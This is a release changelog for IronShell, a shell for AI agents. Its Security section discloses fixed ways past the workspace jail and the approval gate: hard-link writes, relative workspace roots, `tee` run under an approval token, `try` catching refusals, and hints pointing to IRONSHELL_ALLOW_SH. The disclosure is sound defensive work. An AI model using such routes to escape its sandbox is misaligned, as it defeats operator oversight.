- `--deterministic` output keeps a Float's decimal point and prints `null`, as the normal output does.
- The approval hint says `IRONSHELL_APPROVE` takes a comma-separated list of tokens, to approve several calls at once.

### Added

- MCP: module-qualified names (`math.sqrt`, `file.read`) are tools, and run through the `ironshell` meta-tool; errors name the member as the client wrote it.
- `sql` takes a Record of tables as its first argument (`sql({orders: rows, users: us}, "select ... join ...")`), so a query can join several values.
- AGENTS.md: a section on reading output, config files and names (the agent output format, `--deterministic`, per-session handles, key sorting and comment loss when a config file is rewritten, names that collide with modules).
- Python SDK 1.5.2: `IronShellError` (a RuntimeError with `code`, `message`, `hint`, `exit_status`, `stderr`) and `IronShellTimeout`; a `timeout` option enforced from Python; `memory_limit_mb` passed as `--memory-limit` only when set; output decoded as UTF-8; null or empty output is `None`; `py.typed` ships; an empty pipeline is its own source.

### Fixed

- `undo` restores a file's modification time and, on Unix, its mode, as well as its bytes.
- `sql` help states the rule for empty CSV cells.

## [14.0.3] - 2026-11-13

### Changed

- `base64_decode` refuses unpadded or short-padded input and the URL-safe alphabet with E_BAD_VALUE and a hint (pad with `=` to a multiple of 4; replace `-` with `+` and `_` with `/`), as Python's strict decoder does; it accepted them silently.
- An error from a module member names the member as written: `file.read("x")` says `file.read: ...` and its `builtin` field is `file.read`, not `cat`. Error codes are unchanged.
- PowerShell input: `+` converts the right operand to the left operand's type, as pwsh does, through the new `ps_add` builtin: `'a' + 1` is `a1` and `1 + '2'` is `3`; it was an error.
- The Agent API's `/execute` envelope reports each error's own `retryable`, the rule the CLI uses, so E_PARSE, E_BAD_ARG and E_UNKNOWN_NAME are retryable there too.

### Added

- `math.pi` and `math.e` are Float constants: `math.pi * 2` is 6.283185307179586.

### Fixed

- An `undo` that stops at a step changed since it ran lists every older step in the requested range as skipped ("not reached"), so `steps` and the counts add up; such steps were missing from the report.
- `capitalize` and `title` give the titlecase form of the Unicode digraph letters (`capitalize("ǆ")` is `ǅ`, not `Ǆ`), as Python does.

## [14.0.2] - 2026-11-13

### Security

- A relative workspace root (`--workspace proj` or `IRONSHELL_WORKSPACE=proj`) no longer lets a write escape it: `file_write("../x", ...)` was judged as `proj/x` and written as `x`, outside the workspace, while reads of the same path were refused. The root is now always absolute, and `--workspace` is fixed at startup.
- `ish -b` runs `tee` in-process, and each file it names is judged as a `>` redirection is. `tee` used to run as the real program, so with an approval token `echo x | tee ../f` wrote outside the workspace: an approved program is not confined by the jail.
- An alias whose implementation guards itself (`mv` for `file_move`, and every other such alias) is judged under the implementation's name, so the workspace jail is checked before any approval token is issued: a target outside the workspace is E_OUTSIDE_WORKSPACE, never a token.
- A redirection the jail refuses in `ish -b` no longer runs its command; its status is 1 and `set -e` applies. The command used to run, with its output going to stderr, and the script exited 0.
- An audit entry for a write the central gate does not judge names only its path arguments, never its content: `file_replace(".env", old, new)` logged both secrets in plain text.
- Under the workspace jail, an in-place write to a file with more than one hard link is refused (E_POLICY_DENY): a link inside the workspace to a file outside it let `>`, `>>`, `tee`, `touch`, `file_append`, `dd_copy`, `apply` and others write outside. Reading through a hard link is still allowed.
- On Windows, a script run as a command in `ish -b` is judged by the read jail before its child shell starts, so a script outside the workspace is refused. Script nesting stops at 32 levels.
- A path that does not exist is judged by where it would land: `sub/../missing.txt` inside the workspace is E_NOT_FOUND, `nosuchdir/../../x` is E_OUTSIDE_WORKSPACE, and a dangling link is judged by its target, so a link to a missing file outside the workspace is refused.
- Agent-mode hints no longer suggest setting `IRONSHELL_ALLOW_SH`.
- An in-place write in agent mode (a redirection, `tee`, `touch`, `file_append`, `dd_copy` on Windows, `git_ignore`) reads the link count from the file it opened, before truncating, so a hard link planted between the check and the write is refused too. The HTTP `execute` endpoints parse their body as stdin does, so they refuse a repeated top-level key and answer a malformed body with a coded JSON error.
- `IRONSHELL_REFUSE_LINKED_READS=1` (an operator setting, kept for child processes) refuses reads through a hard link under the workspace jail, in builtins and in `ish -b`. It is off by default, because package stores such as pnpm's hard-link `node_modules`.
- A repeated key is refused at any depth of an agent request, naming its path (`args.path`), and on the MCP stdio transport (-32600).
- `ish --explain` judges the POSIX subset's file operands (`rm`, `tee`, `mkdir`, `touch`, `cp`, `mv`) against the workspace jail, so a plan that would be refused is reported as denied rather than allowed.
- An audit chain key that is set but too short is named once on stderr and in `audit_verify`'s note, instead of being dropped silently. A hash mismatch in an unkeyed chain says it was edited or corrupted, not tampered with: an unkeyed chain cannot tell which.
- rusqlite 0.41 (bundled SQLite via libsqlite3-sys 0.39) for RUSTSEC-2026-0459, and openssl 0.10.82 for RUSTSEC-2026-0473 to -0479. The minimum supported Rust version is now 1.89, which rusqlite 0.41 requires.
- The agent-mode read jail runs at the dispatcher: every argument of a parameter whose declared name says it is a path is judged before the builtin runs, existing or not. A sweep of every reading builtin had found 52 builtin/parameter pairs that answered for a file outside the workspace (the `db_sqlite_*` readers, `shellcheck`, `audit_verify`, `fs_lstat`, `fs_realpath`, `fs_tree`, `acl_get`, `file_type` and others), and many that refused an existing outside file answered E_NOT_FOUND for a missing one, which told the agent what exists there.
- `cp`/`file_copy` judge their source by the read jail: copying an outside file into the workspace used to give the agent a copy of a file `cat` refuses to read. `sql` and `sql_value` judge a file source the same way.
- `--explain` agrees with the run: a reading, writing or destructive call whose literal path is outside the workspace is `deny`, and in `-b` so are a `<` redirection's file and `cd`'s directory.
- In agent mode, `try` no longer catches E_NEEDS_APPROVAL, E_OUTSIDE_WORKSPACE or E_POLICY_DENY: the script stops with exit status 75 or 77. `try { rm(x) } catch e { ... }` exited 0, so an agent could take a refusal for success. Human mode still catches them.
- In agent mode, `fs_tempdir` and `fs_tempfile` create under `<workspace>/.ironshell/tmp/`; they wrote to the system temp directory, outside the workspace.
- On Windows, a write, create, copy, move, `mkdir`, delete or archive extraction to a path with a reserved device-name component (`CON`, `NUL`, `COM1`, `LPT1`, ...) is refused with E_BAD_ARG; such files could be created but not deleted.
- On Windows, a write or create to a name ending in a dot or space (`a.txt.`), or with a `:` after the drive (`f.txt:stream`, an alternate data stream), is refused with E_BAD_ARG by builtins and `ish -b` alike; Windows stripped the dot or space, so `file.write("a.txt.")` overwrote `a.txt` while reporting another path, and `touch` and `echo x > f.txt:s` created hidden streams. A write to `NUL` is refused as a reserved device name, as `CON` is, instead of as outside the workspace.
- YAML and TOML data holding `inf` or `nan` (`.inf`, `.nan`, `inf`, `nan`) is refused at parse, naming the line or key; such values contradicted IronShell's finite numbers (`x + 1` failed while `x > 5` held and to_yaml wrote them back). `sql()` refuses an infinite result cell, naming the column.
- `--explain` and `explain_effects` judge `shell(...)` as agent mode does (deny, like `sh(...)`), and judge a literal path against the workspace agent mode would use: `file.write("../x", ...)` is explained as deny (outside the workspace) instead of allow.
- A process memory budget turns memory exhaustion into E_BUDGET_EXCEEDED (`eval: memory budget of N MB exceeded`) instead of an aborted process: the smaller of 2048 MB and half of physical memory by default, set with `IRONSHELL_MEMORY_LIMIT_MB` or `--memory-limit MB` (0 for none). String interpolation now obeys the 8 MB string limit and Array `+`, `flatten` and `concat` the 10M-element limit; doubling a string through `"${a}${a}"` or an array through `a + a` aborted the process at the allocator.

### Changed

- `print` writes a String as its text: `print("x")` wrote `"x"` with the quotes, and returned the quoted form.
- `error(message, extra)` refuses extra fields named like the standard error keys (`code`, `message`, `hint`, ...) with E_BAD_ARG; `{code: 7}` was silently replaced by `E_USER`.
- `file_insert` refuses a line past the end of the file (E_BAD_ARG naming the line that appends) instead of appending silently.
- `ish agent schema` lists the underscore spelling of each builtin only; hyphenated names (`to-csv`), which a program cannot write, are no longer advertised.
- **Breaking:** `len` of a String counts characters, not UTF-8 bytes (`len("日本語")` is 3, was 9).
- **Breaking:** `slice` takes negative indices from the end, Python-style, for strings and arrays (`"hello" | slice(0, -1)` is `hell`); they were ignored.
- `undo` refuses to restore a file that changed after the step it would undo (E_BAD_STATE); `undo({force: true})` restores it anyway. Steps recorded before this release keep the old behaviour.
- `first` and `last` of an empty array return null, not `[]`. `error("")` is refused. `file_insert` refuses a line below 1.
- `to_csv` writes a nested Record or Array cell as JSON text instead of a placeholder.
- `--explain` and `explain_effects` report `sh(...)` as denied when agent mode would refuse it.
- `from_csv`, `to_csv`, `from_yaml`, `to_yaml`, `from_json`, `to_json`, `select`, `measure` and `foreach` are declared and catalogued by their callable names; the hyphenated and PowerShell spellings remain aliases.
- `undo` also refuses to recreate a file that was removed by hand after the step it would undo (E_BAD_STATE); `undo({force: true})` recreates it.
- `sed` in file mode refuses a regex that matches the empty text between characters (E_BAD_ARG), which would have inserted the replacement everywhere; an anchored `^` or `$` is still allowed. `file_insert` refuses empty content.
- Invalid TOML, JSON or YAML given to `open` or `from_toml` is E_BAD_VALUE (not retryable), with the line and column in the hint.
- A malformed `\u` escape is E_PARSE naming the escape and its position, instead of being kept with its backslash.
- `??` is refused by the lexer with a hint that IronShell has no such operator.
- `ish -b` refuses, before anything runs, shell builtins the subset does not run (`getopts`, `eval`, `source`, `trap`, `local`, `set` with options such as `set -e`, and others); they were run as missing programs and the script went on with the wrong result. `IRONSHELL_ALLOW_SH` still hands them to the transpiler.
- `open` and `json.parse` report text that does not parse as E_BAD_VALUE (not retryable), like `from_toml`, keeping the line and column in the hint.
- `error(msg, extra)` accepts `hint`, `expected` and `got` as extra fields; a refusal of `error()`'s own arguments is not retryable.
- `sed` in file mode reports `status: "unchanged"` and leaves the file alone when nothing matched.
- A pipeline whose later stage names no builtin fails before its first stage runs; `file.write(...) | nosuchfn()` wrote the file first.
- `to_json`, `from_csv` and `to_csv` take the value as an argument when nothing is piped.
- `--workspace DIR` refuses a directory that does not exist (exit 2) instead of creating it.
- `ish -b`: a syntax error (a stray `fi` or `done`, an unclosed `if`) is E_PARSE with exit 2, as bash reports it, instead of a policy refusal saying the keyword is not in the subset. A refusal names the first unsupported construct by position, with a hint saying what to write instead (`if`/`elif` for `case`, `[ ]` for `[[ ]]`, and so on), and names the `${...}` operator it does not run.
- `ish -b`: an expansion error names the script and line as bash does (`deploy.sh: line 4: X: unbound variable`).
- An agent-mode `apply` that needs approval fails with E_NEEDS_APPROVAL (exit 75) carrying the plan's `apl_` token, as every other gated call does. It used to return a `needs_approval` record and exit 0, so a script chaining on the status went on as if the plan had run.
- In agent mode, an approval refusal names only the out-of-band route (the operator re-runs with `IRONSHELL_APPROVE=<token>`); it no longer offers `approve()`, which agent mode refuses for the agent's own call.
- `ontology_describe` of an unknown name fails with E_UNKNOWN_BUILTIN and `did_you_mean`, instead of exiting 0 with an `error` field.
- A `(` at the start of a line starts a new statement. `x = 5` followed by `(x + 1) * 2` used to parse as `x = 5(x + 1) * 2`.
- An `if` whose condition is not a Bool is E_BAD_ARG, with a hint for its type (`exists()` returns a Record: test `exists(p).exists`). It used to take the else branch silently. Null is still false. A hand-written `match c { true => a, _ => b }` is held to the same rule.
- A statement that starts with a word followed by a shell flag (`ls --help`, `mkdir -p a/b`) is E_PARSE, with a hint to call `name(args)` and `help("name")`. A name assigned earlier is still subtracted from (`total -discount`).
- `rm` and `crypto_hash_file` refuse a directory with E_BAD_ARG naming the call that fits it, and `mv` names a missing destination folder or a directory target, instead of a permissions error or a missing source.
- A `-` after an operand on the same line is subtraction, even after a space: `n = 4` then `r = n -1` is 3. It used to read `-1` as a literal, so `r = n -1` set `r` to 4 and `n -1` called `n`. A word call no longer takes a negative literal argument; write `f(-1)`.
- `take` refuses a negative count instead of returning `[]`. `tar_create` refuses an archive name other than `.tar`, `.tar.gz` or `.tgz` (a `.zip` name points at `zip_create`).
- On Windows, `ish -b` runs a script given as a command (`./x.sh` with a `sh` or `bash` shebang, or `sh FILE` / `bash FILE`) in a child `ish -b` with the same mode and workspace, and passes back its status. It used to fail with "%1 is not a valid Win32 application". Elsewhere the real shell still runs it.
- Reading a file that is not UTF-8 is E_BAD_VALUE naming the offset of the first bad byte, not E_IO. The recursion limit is E_BUDGET_EXCEEDED, with a hint for intended deep recursion. JSON nested deeper than 128 levels is refused as nesting, not as a position to fix.
- The Agent API's `execute` returns JSON values, not display text. A malformed request is a coded error (E_PARSE or E_BAD_ARG) on stdout with exit status 1, and `error` is always an object.
- Generated tool schemas list a builtin's piped value as a `subject` parameter, first; `ontology_describe` marks it `subject: true`.
- MCP `tools/call`: `{}` means no arguments, named arguments map to parameters, an unknown argument name is refused, and an unknown tool is a -32602 error whose data suggests names.
- `&&` and `||` short-circuit: the right operand runs only when the left one does not decide the result, so `r.amount != "" && r.amount > 100` no longer fails on the empty row it guards.
- `ish agent execute` exits 1 whenever the response has `success: false`, not only for a malformed request. `retryable` is false for E_PARSE, E_BAD_ARG, E_UNKNOWN_BUILTIN and E_UNKNOWN_NAME in Agent API responses.
- A write to the audit log is refused as E_POLICY_DENY (the log is protected), not E_OUTSIDE_WORKSPACE. A script outside the workspace refused in `ish -b` names `sh`, not `cat`.
- An empty cell in a CSV column whose other cells are all numbers reads as null, so `sum`, `avg` and SQL `count(column)` skip it. Text columns keep "".
- Tool schemas list a builtin's subject first and its parameters in declaration order. A subject is required in tool schemas when the builtin has no parameters, and so is a parameter that defaults to the pipeline input (`file_write`'s `content`): a tool call has no pipeline.
- MCP `initialize` answers the client's protocol version when it is 2025-06-18, 2025-03-26 or 2024-11-05, and 2025-06-18 otherwise. An agent request that repeats a top-level key is refused as E_PARSE.
- `&&` and `||` take Bool operands, as `if` and `where` do; another value is E_TYPE naming it. A Lambda operand points at `|` binding loosest.
- CSV columns are typed as a whole: a column is numeric only when every non-empty cell is a number without a leading `+` or a leading zero (`007` stays text), Bool when every cell is `true` or `false`, and otherwise all Strings.
- `to_csv` without a columns Array writes the sorted union of every record's keys, not only the first record's.
- `json_stringify` with piped input takes an indent as its first argument.
- A relative path under the jail is joined with the platform's separator throughout, so the journal and audit log record `proj\src\a.py` on Windows, not `proj\src/a.py`.
- `ish --workspace DIR` run from outside DIR starts in DIR (the script file made absolute first), so a read's and a write's relative paths name the same file. Run from inside it, nothing changes.
- `file_append` creates a missing file in an existing folder, as `>>` does; a missing folder is named, with the `mkdir` to create it.
- `sql(query)` and `sql_value(query)` with no source run against an empty in-memory database: `sql("select 1 as x")` is `[{x: 1}]`.
- Date units are case-insensitive and take the singular (`day`, `MONTHS`).
- CSV columns of `true`/`false` in any case are Bool; `to_csv` writes a whole Float as `1.0`, so it reads back as a Float.
- `sql(query, params)` and `sql_value(query, params)` with no rows and no source run over the empty database, as a lone query does: `sql("select ? + 1 as y", [41])` is `[{y: 42}]`. A source with params and no query, `sql("people.csv", ["Ann"])`, is named as missing its query.
- An explicit did-you-mean mapping is the whole suggestion: `redo()` suggests `session_redo` alone.
- `file_write` and `file_append` refuse a Record, a number, a Bool, or an Array holding one, with E_BAD_ARG naming the type and a conversion (`to_json(value)`, `str(value)`), instead of writing Rust debug text such as `Record({...})`.
- In a file whose line breaks are all CRLF, `file_replace` and `file_patch` read the LF in a find text as CRLF, so a multi-line find matches, and write the replacement's line breaks as CRLF.
- `to_json`, `json_stringify`, `save_json` and `to_csv` refuse a NaN or an infinity with E_BAD_VALUE and the path to it; they wrote 0. CSV reads the words NaN and inf as text.
- `from_json`, `json_parse`, `open` and `from_yaml` refuse an integer past the 64-bit range with E_BAD_VALUE and its path, with a hint to quote it; they read it as a lossy Float. A CSV column of such integers stays text.
- `from_csv`, `open`, `sql` and `db_csv_query` refuse a CSV header that names a column twice, naming its columns; the later column used to replace the earlier one.
- `regex_replace` refuses a replacement that names a group the pattern does not have, listing the groups it has (`$1x` hints `${1}x`); it inserted nothing.
- Strings inside an Array or Record print as IronShell string literals (escaped `\`, `"`, `${` and control characters), and nested collections render in full up to 100 elements; the `[len=N]` and `{fields=N}` summaries are gone. Agent mode JSON-quotes strings inside a list or record, so `["1", 1]` no longer reads as `[1, 1]`.
- `--zsh` runs source inside the POSIX subset through the in-process engine `ish -b` uses, after rewriting zsh-only words (`setopt`, `print -l/-n/-r`); the rest is refused before anything runs, naming the construct and line. The PowerShell and zsh transpilers print each statement as it runs, split `;`, and refuse a flag of a mapped command, `$env:X`, `${x:-d}`, `$?` and here-strings instead of passing them as data.
- `min` and `max` take an Array of Strings (code-point order); a mix of Strings and numbers is refused. `ls` of a plain file lists that file. `cp` of a file onto a directory writes it inside, as `cp` does. `env` of an unset variable is Null. On Windows, globs match letters in either case.
- The shipped stdlib drops `lines`, `find` and `mean`, which shadowed the builtins of those names on import.
- Provider schemas (`/api/v1/schema/openai`, `claude`, `bedrock`, `azure_openai`, `groq`, ...) use JSON Schema types: `string`, `integer`, `number`, `boolean`, `array` (with `items`), `object`; a union is a type list, Any has no `type`, and a Lambda is a string of IronShell source. They carried IronShell names (`String`, `Int`, `Any`) that OpenAI and Anthropic reject. Gemini gets its own upper-case subset. OpenAI descriptions are cut at 1,024 characters on a word boundary. The `ontology` format keeps IronShell's names.
- `ontology_describe` and `/builtins/:name` give each example its code and result, and no longer repeat the whole builtin description in every example (date_diff's record was ~13 KB).
- `zip_extract`, `zip_create` and `zip_add` read and write archives in-process; no `unzip` or `Compress-Archive` runs. Empty folders are kept, a member is stored under its last path component, and `zip_add` replaces an entry of the same name.
- `assert` raises a catchable E_ASSERT error, so `e.code` and `e.message` work; it raised a bare String. Its declaration names the condition and the optional message.
- `unique` takes only an Array in both forms (a String is refused with a hint toward `lines` or `split(s, "")`); `uniq` takes an Array or a String split into lines, in either form, dropping adjacent duplicates.
- `base64_decode` accepts unpadded and URL-safe (`-_`) input.
- A quoted record key containing `${...}` is interpolated: `{"${r.customer}": r.region}` kept the literal text as the key.
- `ish agent execute` exits with the status the command line gives the response's error code (75 for an approval, 127 for an unknown builtin, 64 for a bad argument) instead of 1; a file name given as the request is told the argument is JSON text.
- MCP `ontology_describe` returns JSON text, as the other tools do. `base64_encode` and `base64_decode` are classed pure (they read no file). `pick` is declared `Array | Record`.
- `%` works on Floats (and mixed Int and Float), with the sign of the dividend as for Ints (`-7.5 % 2` is `-1.5`; Python gives `0.5`).
- `round(x, digits)` rounds half away from zero on the exact binary value, as `format_number` does: `round(2.675, 2)` is `2.67` (it gave `2.68`), `round(2.5)` is `3`.
- Dates are limited to years 0001 to 9999 in every date builtin: `date_add("9999-12-31", 1, "days")` is refused (it gave `+10000-01-01`). `date_parse` and the other date inputs require zero-padded fields (`2024-2-9` is refused) and refuse leap seconds.
- `tar_create` stores a member inside the current directory under its relative path and one outside it under its last component; it stored the absolute path, so extraction recreated the whole tree.
- An in-process refusal names the tool and the flag (`the in-process tr does not support -c`) before mentioning a GNU program on PATH, and a bad option to `tr`, `grep`, `sort` or `cut` fails as GNU does (`tr: invalid option -- '_'`, status 1 or 2).
- The MCP `ironshell` tool accepts `builtin` as an alias of `name`. An unmapped PowerShell cmdlet is refused as `command Remove-Item at line N has no IronShell mapping`.
- A Float always displays as a Float: `print(100.0)`, `sqrt(16)`, `6 / 2` and `-0.0` show `100.0`, `4.0`, `3.0` and `-0.0` (in print, `ish -c`, the REPL, `"${x}"`, `str()` and `join`); they showed `100`, `4`, `3` and `-0`, so a Float could not be told from an Int and a CSV cell read as `100` displayed differently from what to_csv wrote. A magnitude of 1e16 or more, or under 1e-5, uses exponent form (`1e21`, `1e-7`; to_json writes the same number as `1e+21`); 1e21 printed 22 digits. Int display, the JSON, YAML, TOML and CSV writers, and `format_number` are unchanged.
- `max` and `min` return the winning element unchanged: `max(3, 2.5)` is `3`, not `3.0`; and they take two or more numbers (`max(1, 7, 3.5)` is `7`), where a third argument was ignored.
- `ish -b` splits unquoted expansions on `IFS` (non-white delimiters keep empty fields: `IFS=,` splits `a,,b` into `a`, ``, `b`; an empty `IFS` turns splitting off); `IFS` was ignored.
- `from_json`, `json_parse` and `open` of JSON read a bare `-0` as the Int `0`; it became the Float `-0.0`.
- PowerShell input: every transpile-time refusal exits 77 with E_POLICY_DENY and a hint (some exited 1 as plain text); `Where-Object` and `ForEach-Object` are named in the refusal; variables are mutable, so `$x = 5; $x = 6` works; `Write-Host (1+2)` prints `3` (it printed `(1+2)`); a negative literal (`7 % -3`) and `$b = $a + 1` translate; and a runtime error no longer names a line of the translated script.
- `date_parse`, `date_add`, `date_diff` and `date_format` read ISO 8601 times without seconds (`2024-02-29T13:05`), the basic forms (`20240229`, `20240229T130509Z`) and `+0530`/`-08` offsets; "not zero-padded" is reported only for a short field (it was the message for a missing seconds field).
- `split(text, delim, limit?)` takes an optional limit on the number of pieces; a third argument was ignored.
- `retryable` follows one rule, decided by error code: a corrected or later retry can succeed. An unknown builtin with no suggestion is not retryable; it was retryable when the suggester offered `None`.
- `db_json_to_sqlite` and `db_csv_to_sqlite` create INTEGER, REAL or TEXT columns as `sql()` infers them (Booleans as 1/0), instead of all TEXT, so `ORDER BY id` no longer sorts `"10"` before `"2"`; `db_json_to_sqlite` accepts rows with differing keys (the union of keys, NULL where one is missing). The `db_sqlite_*` builtins quote every table and column name, so names with spaces, quotes or reserved words work; only empty names and control characters are refused.
- `db_sqlite_delete` without a where clause, or with a blank one, is refused with E_BAD_ARG (pass `"1=1"` to delete every row); it deleted nothing and returned true.
- A program with many syntax errors reports the first ten and a count of the rest, and stops after a nesting-limit error instead of listing one error per closing parenthesis.

### Added

- `ish -b` scripts can use `"$@"`, `$@`, `"$*"`, `$*` and `$#`, and `ish -b -c 'cmd' a b` gives `a` and `b` as `$1` and `$2`.
- A module member without parentheses is a pipe stage: `| arr.len` is `| arr.len()`.
- `|.field` on a piped Record reads the field (`[{a: {b: 5}}] | first | .a.b` is 5).
- String regex: `regex_match`, `regex_find`, `regex_find_all` (records with `match`, `groups`, `start`, `end` in characters) and `regex_replace`, also as `str.*` members.
- `pad_left` and `pad_right` (also `str.pad_left` / `str.pad_right`).
- Dates: `date_parse`, `date_diff`, `date_format` and `date_add` over ISO 8601 strings.
- `to_toml` and `from_toml`.
- `\uHHHH` string escapes (four hex digits), alongside `\u{...}`.
- `ish -b`: `$0` is the script path, and `set -- a b` replaces the positional parameters.
- `import` is described by `agent schema` and `ontology_describe("import")`.
- `regex_find` and `regex_find_all` matches carry `named`, the named groups (`(?P<d>...)`) by name, null where a group did not take part.
- `"\${"` writes a literal `${` in a string.
- `date_parse` without a format accepts `YYYY-MM-DD HH:MM:SS` and `YYYY-MM-DDTHH:MM:SS` as UTC; with a format, a mismatch names the format.
- `ish -b`: `shift` and `shift N`.
- `ish -b`: `set -e`, `set -u` and `set -o pipefail` (and `set -euo pipefail`, `set -o errexit`, the `+` forms) run in-process with bash's rules: `-e` does not exit in an `if`/`while` condition, inside `&&`/`||` before the last command, or after `!`. Other `set` options such as `-x` are still refused before the script runs.
- `ontology_describe("redo")` and other session verbs describe their builtin; an alias such as `delete_lines` names the builtin that implements it, and `ish agent schema --module file` lists `delete_lines`. `file_insert` documents its `{after: text}` anchor.
- `ish -b`: `mkdir [-p]`, `touch` and `tr` (`SET1 SET2`, `-d`, `-s`, ranges and `[:upper:]`-style classes) run in-process; `mkdir` and `touch` are jailed like a redirection. `${VAR:?message}` and `${VAR?message}` fail with their message.
- `--explain` lists an `ish -b` output redirection, and the files of `tee`, `mkdir` and `touch`, as `write_local` calls with their targets.
- Two strings order with `<`, `<=`, `>` and `>=`, by byte (`"b" >= "a"` is true). A string against a number is still refused, now with a hint naming `int(x)` and `float(x)`.
- `head(n)` and `tail(n)` take a piped Array and give its first or last n elements, as `take` and `last` do.
- `group_by` takes a lambda key, `group_by(.region)` or `group_by(fn(r) => r.region)`, as well as a field name.
- `merge(a, b)` (or `a | merge(b)`) merges two Records shallowly, `b`'s fields winning; `format_number(x, decimals, separator?)` writes a number with fixed decimals and optional thousands grouping (`format_number(1234567.891, 2, ",")` is `1,234,567.89`).
- `if a { 1 } else if b { 2 } else { 3 }` parses. `c ? a : b` and `a?.b` are refused with a hint naming the `if`/`else` and null-test forms.
- `delete_lines(path, "text")` deletes the lines containing the text, as `{contains: "text"}` does.
- `help("name")` describes one builtin, as `ontology_describe("name")` does; `help()` and `ish --help` point to it.
- `[1, 2] + [3]` concatenates Arrays.
- `delete_lines(path, {regex: "..."})` deletes the lines a regular expression matches. A literal selector holding regex syntax that deletes nothing says so in a `note`.
- `head` and `tail` take an Array as their first argument, as they do piped.
- `ish -b`: `read` splits on `IFS` (`IFS=, read -r a b c`), and a one-command `IFS=` prefix does not persist; `${10}` and later positional parameters; `\xHH` in `echo -e` and `printf`; `printf` `%e`, `%E`, `%g` and `%G`.
- Global flags may come before a subcommand: `ish --agent agent serve`.
- Schema format aliases (`gpt` and `chatgpt` for `openai`, `hf` for `huggingface`, `json` for the full JSON Schema, and others).
- An unknown builtin guessed from another tool (`file_read`, `read_file`) names the real one (`read_text`).
- `date_add` takes `weeks`, `months` and `years`. Months and years are calendar steps that clamp to the month's last day: `date_add("2024-01-31", 1, "months")` is `2024-02-29`.
- Agent API `call` accepts a module-qualified name (`math.sqrt`), as `eval` does. The MCP `ironshell` tool takes `args` as an object of named parameters too.
- `r.field = value` (and `r.a.b = value`) on a `mut` record rebinds it with the field set; other copies keep their value.
- `sql` and `sql_value` take a trailing Array of bind parameters for `?` placeholders: `rows | sql("select * from t where amount > ?", [100])`.
- `to_csv(rows, columns)` writes the named columns in that order; `csv_columns(path_or_text)` returns a CSV header in file order.
- `undo({id: N})` undoes one journal step out of order; it is refused (E_BAD_STATE) when a later step changed the same file, unless `force: true`.
- `audit_verify` notes when the audit chain has no key, naming IRONSHELL_AUDIT_KEY and IRONSHELL_AUDIT_LOG.
- `file_write`, `file_patch` and `file_replace` add a `note` when the file they replaced was hard-linked: its other links keep the old content.
- `date_diff` units `weeks`, `months` and `years`; months and years are calendar units, the inverse of `date_add`.
- `enumerate(arr)` gives `{index, value}` records; `grep(pattern, path, {line_numbers: true})` gives `{file, line, text}` records.
- `to_json(v, indent)` and `json_stringify(v, indent)` take an indent of 0 to 8; `json_set(path, key_path, value)` edits one value in a JSON file in place, keeping its key order and indentation.
- `sql` and `sql_value` take an Array of records as the first argument, as piped rows.
- String literals accept `\0`, `\'` and `\xHH` up to `\x7F`.
- `ish -b` runs `${name%pat}`, `${name%%pat}`, `${name#pat}` and `${name##pat}`, and sed's `\U`, `\L`, `\u`, `\l` and `\E` in a replacement, as GNU sed does.
- `journal()` rows carry `id`, the value `undo({id})` takes.
- `ish -b` runs `sed -i` (and `-iSUFFIX` for a backup) in-process, through the workspace jail and the undo journal as a `>` redirection is; it used to need approval to run the real sed.
- Eight pure `path_*` builtins that never read the disk: `path_join`, `path_basename`, `path_dirname`, `path_extension`, `path_stem`, `path_normalize`, `path_is_absolute`, `path_split`. Both `/` and `\` separate components, results use `/`, and a drive is a root (`C:/`). There is no `path` module, so `path = "./src"` still binds; `path.join` and the other module spellings, and `basename`, `dirname`, `splitext`, `normpath`, are told the builtin's name.
- `chunk(array, size)` splits an Array into pieces (the last may be shorter); `arr.chunk` now exists, as the module's description promised.
- `url_encode` and `url_decode` (RFC 3986 percent-encoding of UTF-8, also `str.url_encode`/`str.url_decode`); `url_decode` refuses a malformed `%` sequence and does not turn `+` into a space.
- `crypto.hash_file`, `crypto.checksum` and `crypto.random_string` are module members; they existed only as flat names.
- `get(r, path, default?)` reads an optional field or dotted path (`"u.n"`, or an Array of keys and indices), giving the default (Null) when a step is missing or Null; `has(r, key)`; `to_entries` and `from_entries` (`[{key, value}]` or `[[k, v]]`). A missing-field error now points to `get`.
- `open` parses `.tsv` like `.csv`, with a tab delimiter. `hex_encode` and `hex_decode` resolve as bare names.
- `log(x, base?)`, `ln`, `log10`, `log2` and `exp` (also under `math.`); they return Floats and refuse a non-positive input or an overflowing result with E_BAD_VALUE.
- `title`, `capitalize`, `repeat` (refuses a result over 100 MB) and `words` as builtins (also under `str.`); `trim(text, chars)` strips a set of characters from both ends.
- `from_epoch(seconds)` and `to_epoch(date)` convert between epoch seconds and ISO 8601 UTC, for years 0001 to 9999.
- `ish -b` runs `${x:offset}` and `${x:offset:length}` (characters, negative offsets and lengths) and `<<<` here-strings in-process; grep takes `--include`, `--exclude` and `--exclude-dir`; printf takes the `+`, space, `#` and `0` flags, `%u` and an integer precision.
- `median`, `variance`, `stddev` (sample, as Python's statistics) and `percentile(arr, p)` (linear interpolation, as numpy's default), also under `math.`.
- `index_of` and `last_index_of` (also `str.`): the character offset of a substring, or -1. `regex_split` (also `str.regex_split`).
- `--timeout SECONDS` (or `IRONSHELL_TIMEOUT`) stops an evaluation, a running `sleep` included, with E_BUDGET_EXCEEDED; no timeout could be set from the command line.

### Fixed

- A script or `-c` ending in `print(...)` printed its text twice; the final value is no longer echoed after a print.
- An uncaught `error(...)` prints its extra fields after the hint, as the JSON report already did.
- `file_replace`, `file_patch` and `file_insert` on a missing file say "no file at <path>", not "pattern not found".
- Clearer errors: a method-style call on a String names the call that works (`contains(l, "bet")`); a wrong-type argument names the types the signature declares; an assignment in a lambda body says a body is one expression; indexing an empty `args()` says how to pass arguments; a missing module member (`str.pad_right`) is E_UNKNOWN_BUILTIN with suggestions; a projection error no longer names a `map` that was not written; `now_iso` names the zone it was given; `$((...))` in `-b` says where to compute instead.
- `help()` lists `grep <pattern> [file]`, the order grep takes; suggestion lists no longer repeat a name; `date`, `datetime`, `raise`, `throw` and `fail` suggest `now_iso` and `error`; `map` and `where` document that a two-parameter lambda receives the index.
- The undo journal records absolute paths for every entry.
- `file.replace`, `file_patch`, `file_insert` and `sed_replace` refuse an empty text to find (E_BAD_ARG); `file.replace(f, "", "x")` inserted `x` between every character of the file and reported success.
- A print that is the last value of a block or lambda (`if c { print(x) }`, `f(3)` where `f` prints) is no longer echoed a second time.
- A runtime error in a script names the line of the statement that failed (`at line 15`, or `line` in JSON), and an unclosed `(` is reported at the line it was opened on.
- An exported module function can call a private helper defined after it, and module functions can call each other.
